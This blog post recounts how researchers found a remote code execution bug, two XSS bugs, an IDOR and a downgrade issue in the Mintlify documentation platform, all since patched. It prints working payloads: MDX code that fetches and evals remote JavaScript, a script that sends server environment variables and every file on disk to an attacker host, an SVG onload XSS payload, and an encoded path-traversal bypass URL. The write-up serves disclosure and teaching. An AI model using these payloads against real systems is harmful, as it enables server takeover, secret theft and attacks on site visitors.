---
translationKey: "discord-vercel-twitter-was-hacked"
lang: en
title: "The Mintlify supply chain attack"
description: "How three researchers found an RCE and two XSS bugs in Mintlify's documentation platform."
draft: false
tags: ["CVE", "Bug Bounty"]
published: 2025-12-22
---

In late 2025, xyzeva, hackermon and MDL found a set of vulnerabilities in Mintlify, the documentation platform used by Discord, Twitter, Vercel and Cursor. The serious one was remote code execution on Mintlify's servers. The rest let them run JavaScript on customer domains.

The bugs worked like this.

## What Mintlify does

Mintlify hosts documentation built from MDX, which is Markdown with JSX mixed in. That means the files can contain JavaScript expressions, and those expressions have to be rendered somewhere. For static page generation, Mintlify renders them on the server.

That's the part xyzeva looked at first.

## RCE: CVE-2025-67843

xyzeva wanted to know whether an MDX expression could execute arbitrary code during server-side rendering. The test payload was small:

```jsx
{
  !!fetch("https://attacker.kibty.town")
    .then((r) => r.text())
    .then((c) => eval(c));
}
```

Deploying it and visiting the page produced a request from a Vercel/Amazon IP. The code was running on the server.

From there, a bigger script exfiltrated environment variables and application files:

```javascript
const exfil = (data) =>
  fetch("https://attacker.kibty.town", {
    method: "POST",
    body: JSON.stringify(data),
  });
exfil({ files: [{ name: ".env.json", content: JSON.stringify(process.env) }] });
try {
  import("fs").then(async (a) => {
    const arr = [];
    for (const filename of a.readdirSync(".", { recursive: true })) {
      if (a.lstatSync(filename).isDirectory()) continue;
      const content = a.readFileSync(filename, "utf-8");
      arr.push({ name: filename, content });
    }
    console.log(arr.length);
    await exfil({ files: arr });
    console.log("done exfiling");
  });
} catch (error) {
  exfil(error);
}
```

That gave full access to the server environment: environment variables, source files, whatever was on disk. With it, an attacker could poison the Next.js cache for any customer site, run mass XSS on customer domains, take sites down, or trigger PDF exports.

## Targeted XSS: CVE-2025-67842

The second bug was in a route for static images: `/_mintlify/static/[subdomain]/{...path}`. It served assets from a repository, and xyzeva asked whether it could serve assets from another organisation.

It could. This URL returned an SVG hosted under a different Mintlify org:

```
https://discord.com/_mintlify/static/evascoolcompany/xss.svg
```

The SVG contained a payload:

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(window.origin);"/>
```

Visiting the URL executed it. That's one-click XSS on any customer domain, and full exploitation on companies that didn't scope their cookies properly or hosted docs on a subpath.

## The patch bypass: CVE-2025-67845

Mintlify patched the XSS. xyzeva read the patch and found that it didn't handle URL-encoded path traversal.

This URL got around it:

```
https://discord.com/_mintlify/static/discord/images/create-team-owned-app.png%2F..%2F..%2F..%2Fevascoolcompany%2Fxss.svg
```

The payload executed again.

## The smaller bugs

The GitHub IDOR (CVE-2025-67844) came from Mintlify not validating the repository owner and name fields on its API. A user could point them at any authorised repository and read commit details for new commits.

The downgrade issue (CVE-2025-67846) was about old deployments. Mintlify deploys on Vercel, and old vulnerable deployments weren't being removed. Anyone who knew a deployment ID, branch or ref could target the version that still had the bug.

## The fix

Mintlify patched everything after the disclosure. The changes stopped parsing non-simple MDX expressions during SSR, blocked access to assets outside the same organisation, added path traversal checks, validated GitHub repository access, and put passwords on preview deployments while purging the old ones.

## What I take from it

The RCE is the scary one, but the pattern is common: a feature that evaluates user content on the server, a route that trusts a path parameter, and a patch that handles the obvious input but not the encoded one. None of that is exotic. It's the kind of thing you find by reading the route and asking what happens if the input isn't what the developer expected.

## Sources

- [How to Hack Discord, Vercel, and More with One Easy Trick](https://kibty.town/blog/mintlify/)
- [hackermon's write-up](https://gist.github.com/hackermondev/5e2cdc32849405fff6b46957747a2d28)
- [Redacted by Counsel: A supply chain postmortem](https://heartbreak.ing/)
